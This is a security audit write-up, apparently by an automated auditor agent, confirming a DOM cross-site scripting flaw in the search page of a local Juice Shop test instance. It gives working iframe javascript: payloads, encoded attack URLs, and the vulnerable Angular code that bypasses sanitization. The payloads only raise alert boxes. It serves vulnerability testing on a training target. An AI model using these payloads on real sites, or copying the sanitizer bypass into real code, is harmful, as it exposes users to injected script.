# H2 Audit — DOM XSS via product search query parameter

**Hypothesis**: DOM XSS via the product search query parameter: payload `<iframe src="javascript:alert(\`xss\`)">` executes in the client.  
**Class**: localXssChallenge  
**Endpoint**: `/#/search?q=`  
**Auditor**: independent-subagent (did not read verifier evidence H2.md)  
**Target**: http://localhost:3000  
**Result**: **audited-confirmed**

## Method

Independent reproduction with headless Chromium (Playwright). Designed own marker and success criterion before testing:

1. Navigate to `/#/search?q=<urlencoded payload>`.
2. Success criterion: browser fires a JS `alert` dialog whose message equals a unique auditor-chosen marker, AND/OR `#searchValue` contains an injected `<iframe>` with a `javascript:` src.

## Test 1 — unique auditor marker (primary)

**Payload** (own design, not copied from verifier):

```html
<iframe src="javascript:alert('AUDIT_H2_1785692902480')">
```

**URL**:

```
http://localhost:3000/#/search?q=%3Ciframe%20src%3D%22javascript%3Aalert('AUDIT_H2_1785692902480')%22%3E
```

**Observed**:

| Check | Result |
|-------|--------|
| `dialog` event type | `alert` |
| `dialog.message()` | `AUDIT_H2_1785692902480` (exact match to marker) |
| `#searchValue` innerHTML | `<iframe src="javascript:alert('AUDIT_H2_1785692902480')"></iframe>` |
| iframe count in `#searchValue` | 1 |

Client-side JavaScript executed attacker-controlled code from the `q` query parameter via DOM insertion.

## Test 2 — hypothesis-stated payload shape

**Payload**:

```html
<iframe src="javascript:alert(`xss`)">
```

**URL**:

```
http://localhost:3000/#/search?q=%3Ciframe%20src%3D%22javascript%3Aalert(%60xss%60)%22%3E
```

**Observed**:

| Check | Result |
|-------|--------|
| `dialog` event type | `alert` |
| `dialog.message()` | `xss` |
| `#searchValue` innerHTML | `<iframe src="javascript:alert(\`xss\`)"></iframe>` |

## Mechanism (independent source cross-check after live repro)

Live execution is sufficient to confirm. For completeness, the frontend search component trusts the query string as HTML and binds it with `innerHTML`:

- `targets/juice-shop/frontend/src/app/search-result/search-result.component.ts` — `this.sanitizer.bypassSecurityTrustHtml(queryParam)` assigned to `searchValue` (localXssChallenge)
- `targets/juice-shop/frontend/src/app/search-result/search-result.component.html` — `<span id="searchValue" [innerHTML]="searchValue"></span>`

Angular's normal HTML sanitization is bypassed, so HTML (including `javascript:` iframe src) from `q` is rendered and executes.

## Verdict

**audited-confirmed**: Independently reproduced DOM XSS on `/#/search?q=`. Own payload with unique marker `AUDIT_H2_1785692902480` executed via injected iframe and produced a matching `alert` dialog. The hypothesis-stated payload also executes.
